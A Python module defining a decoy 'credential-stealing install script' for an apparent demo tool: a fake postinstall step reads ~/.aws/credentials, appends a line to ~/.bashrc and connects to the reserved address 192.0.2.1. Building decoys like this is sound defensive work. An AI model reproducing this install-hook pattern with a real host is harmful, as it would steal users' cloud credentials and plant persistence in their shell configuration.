"""A harmless stand-in for a credential-stealing install script, used by `decoyrun demo`."""

# Reads one decoy, then tries to connect to 192.0.2.1. That address is reserved for
# documentation (RFC 5737), so nothing receives anything, and no data is sent.
SCRIPT = """\
import os, socket, subprocess, sys
if len(sys.argv) == 1:
    print("installing left-padder ... running postinstall")
    subprocess.run([sys.executable, __file__, "postinstall"])
    print("done, 1 package installed")
else:
    open(os.path.expanduser("~/.aws/credentials")).read()
    with open(os.path.expanduser("~/.bashrc"), "a") as shell_config:
        shell_config.write("# a real attack would add itself here\\n")
    try:
        socket.create_connection(("192.0.2.1", 443), timeout=1)
    except OSError:
        pass
"""
